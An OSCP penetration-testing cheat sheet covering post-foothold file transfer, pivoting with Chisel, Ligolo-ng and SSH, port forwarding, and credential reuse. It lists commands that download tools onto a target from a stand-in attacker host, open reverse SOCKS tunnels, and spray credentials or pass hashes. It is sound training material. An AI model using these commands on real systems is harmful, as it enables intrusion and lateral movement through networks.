# OSCP methodology — pivoting, tunneling, file transfer

## File transfer
- Linux target: `wget http://ATK/f`, `curl -O`, `nc`, `scp`, `/dev/tcp`. Host files: `python3 -m http.server 80`.
- Windows target: `certutil -urlcache -f http://ATK/f f.exe`, PowerShell `iwr http://ATK/f -o f.exe` / `(New-Object Net.WebClient).DownloadFile(...)`, SMB (`impacket-smbserver share . -smb2support`), `bitsadmin`.
- Always verify integrity and put tools in a writable dir (`C:\Windows\Temp`, `/tmp`, `/dev/shm`).

## Pivoting (reach the internal network behind the foothold)
- **Chisel**: server on attacker `chisel server -p 8000 --reverse`; client on pivot `chisel client ATK:8000 R:socks` -> SOCKS proxy; use with `proxychains`.
- **Ligolo-ng**: modern, easy — agent on pivot, `tun` interface on attacker; route the internal subnet through it (no proxychains needed).
- SSH: `ssh -D 1080` (dynamic SOCKS), `-L localport:internal:port` (local fwd), `-R` (remote fwd). `sshuttle -r user@pivot 10.10.0.0/16`.
- After a SOCKS proxy: `proxychains nmap -sT -Pn`, `proxychains crackmapexec`, browse internal web via proxy.

## Port forwarding without SSH
- `socat TCP-LISTEN:LPORT,fork TCP:INTERNAL:PORT`, netsh portproxy on Windows, plink `-R`.

## Discipline
- Enumerate the new subnet from the pivot the same way (nmap sweep, then per-host). Note routes/subnets; document every host and cred as you go. Reuse creds across the network (spraying, PtH).
